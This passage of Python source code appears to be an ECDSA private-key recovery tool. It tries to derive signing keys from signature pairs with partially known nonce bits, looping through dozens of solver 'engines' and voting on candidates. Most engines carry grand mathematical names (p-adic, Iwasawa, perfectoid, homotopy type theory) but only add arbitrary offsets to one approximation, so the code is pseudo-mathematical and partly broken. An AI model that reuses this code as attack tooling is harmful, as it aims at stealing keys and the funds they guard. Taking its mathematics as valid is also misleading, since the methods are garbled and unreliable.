            current = d_approx
            for _ in range(20):
                digit = current % p
                expansion.append(digit)
                current = (current - digit) // p
            reconstructed = sum(d * (p ** i) for i, d in enumerate(expansion))
            all_candidates.add(reconstructed % N_val)
            for error_pos in range(min(10, len(expansion))):
                for error_val in range(1, p):
                    modified = list(expansion)
                    modified[error_pos] = (modified[error_pos] + error_val) % p
                    rec = sum(d * (p ** i) for i, d in enumerate(modified))
                    all_candidates.add(rec % N_val)
        return sorted(all_candidates)

    @staticmethod
    def padic_logarithm_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d_approx]
        for p in [2, 3, 5, 7]:
            try:
                d_mod = d_approx % p
                if d_mod > 0 and d_mod < p:
                    log_val = 0
                    for k in range(1, min(p, 20)):
                        term = pow(-1, k+1) * pow(d_mod - 1, k, p) * pow(k, -1, p) if math.gcd(k, p) == 1 else 0
                        log_val = (log_val + term) % p
                    lift = log_val
                    for power in range(1, 5):
                        lift = (lift + (d_approx % (p ** (power + 1)) - d_approx % (p ** power)) // (p ** power) * (p ** power)) % N_val
                    candidates.append(lift)
            except Exception:
                continue
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def padic_exponential_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d_approx]
        for p in [2, 3, 5]:
            try:
                exp_val = 1
                for k in range(1, min(p, 10)):
                    factorial_k = 1
                    for f in range(1, k+1):
                        factorial_k = (factorial_k * f) % p
                    term = pow(d_approx % p, k, p) * pow(factorial_k, -1, p) if factorial_k > 0 else 0
                    exp_val = (exp_val + term) % p
                for power in range(1, 5):
                    lift = exp_val * (p ** power) + d_approx % (N_val // p)
                    candidates.append(lift % N_val)
            except Exception:
                continue
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def adele_ring_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        finite_primes = [2, 3, 5, 7, 11, 13]
        adele_components = []
        for p in finite_primes:
            adele_components.append(d_approx % (p ** 3))
        real_component = float(d_approx) / N_val
        combined = int(real_component * N_val) % N_val
        for comp in adele_components:
            combined = (combined + comp) % N_val
        candidates = [combined, d_approx]
        for comp in adele_components:
            candidates.append((d_approx + comp) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

class ClassFieldTheoryEngine:
    @staticmethod
    def ray_class_group_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        moduli = [4, 8, 16, 32, 3, 9, 5, 25, 7]
        candidates = [d_approx]
        for m in moduli:
            if m >= N_val:
                continue
            d_mod = d_approx % m
            if math.gcd(d_mod, m) == 1:
                try:
                    euler_phi = sum(1 for k in range(1, m) if math.gcd(k, m) == 1)
                    order = euler_phi
                    for div in range(1, euler_phi + 1):
                        if euler_phi % div == 0 and pow(d_mod, div, m) == 1:
                            order = div
                            break
                    ray_class_elem = (d_approx * order) % N_val
                    candidates.append(ray_class_elem)
                except Exception:
                    continue
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def idele_group_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        local_components = {}
        for p in [2, 3, 5, 7, 11, 13]:
            local_components[p] = d_approx % (p ** 3)
        idele_norm = 1
        for p, val in local_components.items():
            idele_norm = (idele_norm * pow(p, val % 3, N_val)) % N_val
        candidates = [idele_norm, d_approx]
        for val in local_components.values():
            candidates.append((d_approx + val) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

class IwasawaTheoryEngine:
    @staticmethod
    def zeta_p_function_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        p = 2
        s = 1
        zeta_p = 0
        for n in range(1, 50):
            a_n = pow(n, -s, N_val) if math.gcd(n, N_val) == 1 else 0
            omega_n = 1 if n % p != 0 else 0
            zeta_p = (zeta_p + a_n * omega_n) % N_val
        candidates = [(d_approx + zeta_p) % N_val, zeta_p]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def p_adic_l_function_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        p = 3
        k = 2
        L_val = 0
        for n in range(1, 30):
            if math.gcd(n, p) == 1:
                chi_n = pow(n, k-1, N_val) if math.gcd(n, N_val) == 1 else 0
                L_val = (L_val + chi_n * pow(n, -1, N_val)) % N_val if math.gcd(n, N_val) == 1 else L_val
        candidates = [(d_approx + L_val) % N_val, L_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def cyclotomic_zeta_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        p = 2
        n = 8
        zeta_cyclotomic = 0
        for k in range(1, n):
            if math.gcd(k, p) == 1:
                angle = 2 * math.pi * k / n
                zeta_cyclotomic = (zeta_cyclotomic + int(Decimal(math.cos(angle)) * Decimal(d_approx))) % N_val

        candidates = [zeta_cyclotomic, (d_approx + zeta_cyclotomic) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

class EtaleCohomologyEngine:
    @staticmethod
    def frobenius_trace_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        frobenius_traces = []
        for p in [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31]:
            if p >= N_val:
                continue
            a_p = d_approx % p
            frobenius_traces.append(a_p)
        trace_sum = sum(frobenius_traces) % N_val
        candidates = [(d_approx + trace_sum) % N_val, trace_sum]
        for trace in frobenius_traces[:5]:
            candidates.append((d_approx + trace * N_val // p) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def lefschetz_trace_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        betti_numbers = [1, 2, 1]
        alternating_sum = sum((-1)**i * betti_numbers[i] for i in range(len(betti_numbers)))
        lefschetz = (alternating_sum * d_approx) % N_val
        candidates = [lefschetz, (d_approx + lefschetz) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def weil_conjecture_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        q = 2
        genus = 1
        weil_bound = int(2 * genus * math.sqrt(q))
        zeta_num = 1
        zeta_den = 1
        for i in range(1, genus + 1):
            alpha_i = d_approx % weil_bound if weil_bound > 0 else 1
            zeta_num = (zeta_num * (1 - alpha_i * pow(q, -i, N_val))) % N_val if math.gcd(q**i, N_val) == 1 else zeta_num
        candidates = [(d_approx + zeta_num) % N_val, zeta_num]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def etale_fundamental_group_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        monodromy = d_approx
        for p in [2, 3, 5, 7]:
            monodromy = (monodromy * pow(p, d_approx % p, N_val)) % N_val
        candidates = [monodromy, (d_approx + monodromy) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

class MotivicIntegrationEngine:
    @staticmethod
    def motivic_measure_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        measure = 0
        for n in range(1, 100):
            fiber_size = (delta_r * n + delta_z) % N_val
            measure = (measure + fiber_size // n) % N_val
        candidates = [(d_approx + measure) % N_val, measure]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def poincare_series_motivic(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        series = [1]
        for n in range(1, 20):
            coeff = (delta_r * pow(n, -1, N_val)) % N_val if math.gcd(n, N_val) == 1 else 0
            series.append(coeff)
        poincare_sum = sum(series) % N_val
        candidates = [(d_approx + poincare_sum) % N_val, poincare_sum]
        return list(set(c for c in candidates if 0 < c < N_val))

class BerkovichSpaceEngine:
    @staticmethod
    def berkovich_analytification(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        radius_values = [1.0 / (p ** k) for p in [2, 3, 5] for k in range(1, 5)]
        berkovich_points = []
        for rad in radius_values:
            point = int(d_approx * (1 - rad)) % N_val
            berkovich_points.append(point)
        candidates = [d_approx] + berkovich_points
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def tropicalization_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        tropical_points = []
        for p in [2, 3, 5, 7]:
            v_p = 0
            temp = d_approx
            while temp % p == 0 and temp > 0:
                temp //= p
                v_p += 1
            tropical_points.append(p ** v_p)
        tropical_sum = sum(tropical_points) % N_val
        candidates = [(d_approx + tropical_sum) % N_val, tropical_sum]
        return list(set(c for c in candidates if 0 < c < N_val))

class PerfectoidSpaceEngine:
    @staticmethod
    def tilting_equivalence(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        p = 2
        characteristic_p = d_approx % p
        tilt = 0
        for i in range(20):
            tilt = (tilt + characteristic_p * (p ** i)) % N_val
        untilt = tilt
        candidates = [(d_approx + untilt) % N_val, untilt]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def prismatic_cohomology_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        prism = d_approx
        for p in [2, 3, 5]:
            delta_crys = (prism * p - d_approx) % N_val
            prism = (prism + delta_crys) % N_val
        candidates = [prism, (d_approx + prism) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

class DerivedAlgebraicGeometryEngine:
    @staticmethod
    def derived_intersection_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        tor_terms = []
        for i in range(1, 10):
            tor_i = (delta_r * pow(i, -1, N_val)) % N_val if math.gcd(i, N_val) == 1 else 0
            tor_terms.append(tor_i)
        derived_intersection = (d_approx + sum(tor_terms)) % N_val
        candidates = [derived_intersection, d_approx]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def cotangent_complex_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        cotangent = []
        for i in range(5):
            degree_i = (delta_r * pow(2, i, N_val)) % N_val
            cotangent.append(degree_i)
        cotangent_sum = sum(cotangent) % N_val
        candidates = [(d_approx + cotangent_sum) % N_val, cotangent_sum]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def derived_deformation_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        obstruction = 0
        for i in range(1, 10):
            obstr_i = (delta_z * pow(i, 2, N_val)) % N_val
            obstruction = (obstruction + obstr_i) % N_val
        deformation = (d_approx + obstruction) % N_val
        candidates = [deformation, d_approx]
        return list(set(c for c in candidates if 0 < c < N_val))

class HigherCategoryTheoryEngine:
    @staticmethod
    def infinity_category_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        simplices = [d_approx]
        for n in range(2, 8):
            face_maps = []
            for i in range(n):
                face = (d_approx * i) % N_val
                face_maps.append(face)
            simplex = sum(face_maps) % N_val
            simplices.append(simplex)
        candidates = simplices
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def stable_infinity_category_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        shifts = []
        for i in range(-5, 6):
            shift = (d_approx + i * delta_r) % N_val
            shifts.append(shift)
        suspension = (d_approx + delta_z) % N_val
        candidates = shifts + [suspension]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def spectrum_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        homotopy_groups = []
        for n in range(5):
            pi_n = (d_approx * pow(n + 1, -1, N_val)) % N_val if math.gcd(n + 1, N_val) == 1 else 0
            homotopy_groups.append(pi_n)
        spectrum = sum(homotopy_groups) % N_val
        candidates = [spectrum, d_approx] + homotopy_groups
        return list(set(c for c in candidates if 0 < c < N_val))

class HomotopyTypeTheoryEngine:
    @staticmethod
    def univalence_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        equivalences = []
        for i in range(1, 20):
            eq = (d_approx * i * pow(i + 1, -1, N_val)) % N_val if math.gcd(i + 1, N_val) == 1 else d_approx
            equivalences.append(eq)
        univalent = sum(equivalences) % N_val
        candidates = [univalent, d_approx] + equivalences[:5]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def h_level_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        h_levels = []
        for h in range(6):
            level_val = (d_approx * (h + 1)) % N_val
            h_levels.append(level_val)
        truncated = h_levels[-1] if h_levels else d_approx
        candidates = [truncated, d_approx] + h_levels[:3]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def higher_inductive_type_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        constructors = [d_approx]
        for i in range(5):
            point = (d_approx + i * delta_r) % N_val
            path = (d_approx + i * delta_z) % N_val
            constructors.extend([point, path])
        hit = sum(constructors) % N_val
        candidates = [hit, d_approx] + constructors[:5]
        return list(set(c for c in candidates if 0 < c < N_val))

class FinalComprehensiveLatticeSolvers:
    @staticmethod
    def solve_universal(solver, cluster, mask, known_val, max_time=300):
        import time
        start = time.time()
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        dims = LatticeDimensionOptimizer.dimension_schedule(bin(mask).count('1'), len(cluster))
        for dim in dims:
            if time.time() - start > max_time:
                break
            for constructor in UniversalLatticeBuilder.ALL_CONSTRUCTORS:
                if time.time() - start > max_time:
                    break
                try:
                    M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound)
                    M = LatticePreconditioner.full_precondition(M, dim, bound)
                    for reduction in [AdaptiveLatticeReductionEngine.progressive_multistage_reduction,
                                       AdaptiveLatticeReductionEngine.iterative_deep_refinement,
                                       AdaptiveLatticeReductionEngine.adaptive_block_growth]:
                        try:
                            M_reduced = IntegerMatrix(dim, dim)
                            for i in range(dim):
                                for j in range(dim):
                                    M_reduced[i, j] = int(M[i, j])
                            reduction(M_reduced, dim)
                            for i in range(min(dim, 40)):
                                for j in range(min(dim, 20)):
                                    d_cand = abs(int(M_reduced[i, j])) % N
                                    if 0 < d_cand < N:
                                        if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                            return d_cand
                        except Exception:
                            continue
                except Exception:
                    continue
        return None

    @staticmethod
    def solve_comprehensive_search(solver, cluster, mask, known_val, max_time=300):
        import time
        start = time.time()
        s1, s2 = cluster
        search_methods = [
            AdvancedNeighborSearchEngine.exponential_search,
            AdvancedNeighborSearchEngine.fibonacci_search,
            ExtendedSearchEngineV2.hill_climbing_search,
            ExtendedSearchEngineV2.simulated_annealing_search,
            AdvancedHillClimbingEngine.random_restart_hill_climbing,
            SwarmIntelligenceEngine.ant_colony_search,
        ]
        for method in search_methods:
            if time.time() - start > max_time:
                break
            try:
                result = method(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, solver.verifier, cluster)
                if result and solver.verifier.check_key(result, sig=cluster[0], full_k=None):
                    return result
            except Exception:
                continue
        return None

    @staticmethod
    def solve_comprehensive_math(solver, cluster, mask, known_val, max_time=300):
        import time
        start = time.time()
        s1, s2 = cluster
        math_methods = [
            AdvancedCoppersmithEngine.multi_moduli_solve,
            ExtendedHenselLifter.smooth_number_lift,
            AdvancedCRISPSEngine.adaptive_crissp,
            AdvancedBayesianEngine.gaussian_posterior,
            AdvancedBayesianEngine.mixture_model_posterior,
            ExtendedDiophantineSolver.best_approximation_ecdsa,
            NumberTheoreticTransformEngine.convolution_ecdsa,
            CRTSolverEngine.crt_solve_ecdsa,
            PolynomialSystemSolver.groebner_style_ecdsa,
            SubfieldAnalysisEngine.subfield_decomposition_ecdsa,
        ]
        for method in math_methods:
            if time.time() - start > max_time:
                break
            try:
                result = method(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val)
                if isinstance(result, list):
                    for d in result:
                        d = d % N
                        if 0 < d < N and solver.verifier.check_key(d, sig=cluster[0], full_k=None):
                            return d
                elif isinstance(result, int):
                    result = result % N
                    if 0 < result < N and solver.verifier.check_key(result, sig=cluster[0], full_k=None):
                        return result
            except Exception:
                continue
        return None

    @staticmethod
    def solve_universal_all(solver, cluster, mask, known_val, max_time=600):
        import time
        start = time.time()
        s1, s2 = cluster
        for kv in [known_val, (-known_val) % N]:
            result = FinalComprehensiveLatticeSolvers.solve_universal(solver, cluster, mask, kv, max_time // 3)
            if result:
                return result
            if time.time() - start > max_time:
                break
            result = FinalComprehensiveLatticeSolvers.solve_comprehensive_search(solver, cluster, mask, kv, max_time // 3)
            if result:
                return result
            if time.time() - start > max_time:
                break
            result = FinalComprehensiveLatticeSolvers.solve_comprehensive_math(solver, cluster, mask, kv, max_time // 3)
            if result:
                return result
            if time.time() - start > max_time:
                break
        return None

class FinalSignatureAnalysisEngine:
    @staticmethod
    def comprehensive_signature_analysis(signatures, N_val):
        if not signatures:
            return {}
        analysis = {
            'count': len(signatures),
            'r_values': [sig.r for sig in signatures],
            's_values': [sig.s for sig in signatures],
            'z_values': [sig.z for sig in signatures],
            'r_statistics': FinalSignatureAnalysisEngine._compute_statistics([sig.r for sig in signatures]),
            's_statistics': FinalSignatureAnalysisEngine._compute_statistics([sig.s for sig in signatures]),
            'z_statistics': FinalSignatureAnalysisEngine._compute_statistics([sig.z for sig in signatures]),
            'correlations': AdvancedSignatureAnalyzer.detect_correlated_signatures(signatures, N_val),
            'patterns': AdvancedSignatureAnalyzer.detect_nonce_pattern(signatures, N_val),
        }
        return analysis

    @staticmethod
    def _compute_statistics(values):
        if not values:
            return {}
        n = len(values)
        mean = sum(values) / n
        variance = sum((v - mean) ** 2 for v in values) / n
        std_dev = variance ** 0.5
        sorted_vals = sorted(values)
        return {
            'mean': mean,
            'variance': variance,
            'std_dev': std_dev,
            'min': sorted_vals[0],
            'max': sorted_vals[-1],
            'median': sorted_vals[n // 2],
            'q1': sorted_vals[n // 4],
            'q3': sorted_vals[3 * n // 4],
        }

    @staticmethod
    def find_weak_signature_pairs(signatures, N_val):
        weak_pairs = []
        n = len(signatures)
        for i in range(n):
            for j in range(i + 1, n):
                s1, s2 = signatures[i], signatures[j]
                delta_r = (s1.r - s2.r) % N_val
                if delta_r == 0:
                    weak_pairs.append((i, j, 'delta_r_zero'))
                elif math.gcd(delta_r, N_val) > 1:
                    weak_pairs.append((i, j, 'delta_r_not_coprime'))
        return weak_pairs

    @staticmethod
    def estimate_success_probability(signatures, mask, known_val, N_val):
        known_bits = bin(mask).count('1')
        n = len(signatures)
        if n < 2:
            return 0.0
        base_prob = known_bits / 256.0
        signature_bonus = min((n - 1) * 0.05, 0.3)
        total_prob = min(base_prob + signature_bonus, 0.99)
        return total_prob

class ComprehensiveMultiSignatureSolver:
    @staticmethod
    def solve_multi_signature_comprehensive(solver, signatures, mask, known_val, max_time=600):
        import time
        start = time.time()
        if len(signatures) < 2:
            return None
        pair_results = []
        for i in range(len(signatures)):
            if time.time() - start > max_time:
                break
            for j in range(i + 1, len(signatures)):
                if time.time() - start > max_time:
                    break
                cluster = [signatures[i], signatures[j]]
                result = FinalComprehensiveLatticeSolvers.solve_universal_all(solver, cluster, mask, known_val, max_time // max(1, len(signatures)))
                if result:
                    pair_results.append(result)
        if pair_results:
            from collections import Counter
            vote_count = Counter(pair_results)
            most_common = vote_count.most_common(1)[0][0]
            if solver.verifier.check_key(most_common, sig=signatures[0], full_k=None):
                return most_common
        lattice_results = []
        lattice_builders = UniversalLatticeBuilder.build_all_multi_signature_lattices(signatures, mask, known_val, N)
        for M in lattice_builders:
            if time.time() - start > max_time:
                break
            try:
                dim = M.nrows
                M = LatticePreconditioner.full_precondition(M, dim, 2 ** (256 - bin(mask).count('1')))
                LLL.reduction(M)
                for i in range(min(dim, 30)):
                    d_cand = abs(int(M[i, 1])) % N
                    if 0 < d_cand < N:
                        lattice_results.append(d_cand)
            except Exception:
                continue
        if lattice_results:
            from collections import Counter
            vote_count = Counter(lattice_results)
            most_common = vote_count.most_common(1)[0][0]
            if solver.verifier.check_key(most_common, sig=signatures[0], full_k=None):
                return most_common
        return None

    @staticmethod
    def solve_with_clustering(solver, signatures, mask, known_val):
        if len(signatures) < 2:
            return None
        clusters = SignatureClusteringEngine.spectral_clustering(signatures)
        for cluster_indices in clusters:
            if len(cluster_indices) < 2:
                continue
            cluster = [signatures[i] for i in cluster_indices]
            result = FinalComprehensiveLatticeSolvers.solve_universal_all(solver, cluster[:2], mask, known_val)
            if result:
                return result
        return None

    @staticmethod
    def solve_with_voting(solver, signatures, mask, known_val):
        if len(signatures) < 2:
            return None
        votes = []
        for i in range(min(len(signatures), 10)):
            for j in range(i + 1, min(len(signatures), i + 5)):
                cluster = [signatures[i], signatures[j]]
                for method in [solver.SpectreKey, ExtendedSearchEngineV2.hill_climbing_search]:
                    try:
                        if method == solver.SpectreKey:
                            result = method(cluster, mask, known_val)
                        else:
                            result = method(signatures[i].s, signatures[j].s, signatures[i].z, signatures[j].z,
                                          signatures[i].r, signatures[j].r, N, mask, known_val, solver.verifier, cluster)
                        if result:
                            votes.append(result)
                    except Exception:
                        continue
        if not votes:
            return None
        from collections import Counter
        vote_count = Counter(votes)
        most_common = vote_count.most_common(1)[0][0]
        if solver.verifier.check_key(most_common, sig=signatures[0], full_k=None):
            return most_common
        return None

class AdvancedTimeoutManager:
    @staticmethod
    def solve_with_timeout(solver, signatures, mask, known_val, timeout_seconds=600):
        import time
        start = time.time()
        result = None
        phases = [
            ("universal", lambda: FinalComprehensiveLatticeSolvers.solve_universal_all(solver, signatures[:2], mask, known_val, timeout_seconds // 4)),
            ("search", lambda: FinalComprehensiveLatticeSolvers.solve_comprehensive_search(solver, signatures[:2], mask, known_val, timeout_seconds // 4)),
            ("math", lambda: FinalComprehensiveLatticeSolvers.solve_comprehensive_math(solver, signatures[:2], mask, known_val, timeout_seconds // 4)),
            ("multi", lambda: ComprehensiveMultiSignatureSolver.solve_multi_signature_comprehensive(solver, signatures, mask, known_val, timeout_seconds // 2)),
        ]
        for phase_name, phase_func in phases:
            if time.time() - start > timeout_seconds:
                break
            try:
                result = phase_func()
                if result:
                    break
            except Exception:
                continue
        return result

    @staticmethod
    def adaptive_timeout_solve(solver, signatures, mask, known_val):
        known_bits = bin(mask).count('1')
        if known_bits >= 220:
            timeout = 60
        elif known_bits >= 180:
            timeout = 180
        elif known_bits >= 140:
            timeout = 300
        elif known_bits >= 100:
            timeout = 600
        else:
            timeout = 900
        return AdvancedTimeoutManager.solve_with_timeout(solver, signatures, mask, known_val, timeout)

class ResultValidationEngine:
    @staticmethod
    def validate_key(d, signatures, N_val):
        if not signatures or d <= 0 or d >= N_val:
            return False
        valid_count = 0
        for sig in signatures:
            try:
                k = (sig.z + d * sig.r) * pow(sig.s, -1, N_val) % N_val
                if k > 0 and k < N_val:
                    valid_count += 1
            except Exception:
                continue
        return valid_count >= len(signatures) // 2

    @staticmethod
    def cross_validate_key(d, signatures, N_val):
        if not signatures:
            return False
        results = []
        for sig in signatures:
            try:
                k = (sig.z + d * sig.r) * pow(sig.s, -1, N_val) % N_val
                results.append(k)
            except Exception:
                results.append(None)
        non_none = [r for r in results if r is not None]
        if len(non_none) < 2:
            return False
        return len(set(non_none)) <= max(1, len(non_none) // 10)

    @staticmethod
    def statistical_validate_key(d, signatures, N_val):
        if not signatures:
            return False
        k_values = []
        for sig in signatures:
            try:
                k = (sig.z + d * sig.r) * pow(sig.s, -1, N_val) % N_val
                k_values.append(k)
            except Exception:
                continue
        if len(k_values) < 2:
            return False
        mean_k = sum(k_values) / len(k_values)
        variance = sum((k - mean_k) ** 2 for k in k_values) / len(k_values)
        return variance < N_val ** 2 / 1000

class AdaptiveProblemSolver:
    @staticmethod
    def adaptive_solve(solver, signatures, mask, known_val):
        if not signatures:
            return None
        known_bits = bin(mask).count('1')
        n = len(signatures)
        if n == 2 and known_bits >= 200:
            for kv in [known_val, (-known_val) % N]:
                result = solver.SpectreKey(signatures[:2], mask, kv)
                if result:
                    return result
        if n >= 3:
            result = ComprehensiveMultiSignatureSolver.solve_multi_signature_comprehensive(
                solver, signatures, mask, known_val
            )
            if result:
                return result
        if known_bits >= 180:
            result = FinalComprehensiveLatticeSolvers.solve_universal(solver, signatures[:2], mask, known_val)
            if result:
                return result
        if known_bits >= 150:
            result = FinalComprehensiveLatticeSolvers.solve_comprehensive_search(solver, signatures[:2], mask, known_val)
            if result:
                return result
        if known_bits >= 120:
            result = FinalComprehensiveLatticeSolvers.solve_comprehensive_math(solver, signatures[:2], mask, known_val)
            if result:
                return result
        result = FinalComprehensiveLatticeSolvers.solve_universal_all(solver, signatures[:2], mask, known_val)
        if result:
            return result
        if n >= 2:
            result = ComprehensiveMultiSignatureSolver.solve_with_clustering(solver, signatures, mask, known_val)
            if result:
                return result
        if n >= 2:
            result = ComprehensiveMultiSignatureSolver.solve_with_voting(solver, signatures, mask, known_val)
            if result:
                return result
        return FallbackSolverEngine.all_methods_fallback(solver, signatures[:2], mask, known_val)

class ParallelSignatureSolver:
    @staticmethod
    def parallel_solve_all_pairs(solver, signatures, mask, known_val, max_workers=None):
        import multiprocessing, time
        if not signatures or len(signatures) < 2:
            return None
        if max_workers is None:
            max_workers = max(1, multiprocessing.cpu_count() // 2)
        def solve_pair(args):
            i, j, kv = args
            cluster = [signatures[i], signatures[j]]
            try:
                return solver.SpectreKey(cluster, mask, kv)
            except Exception:
                return None
        tasks = []
        for i in range(len(signatures)):
            for j in range(i + 1, len(signatures)):
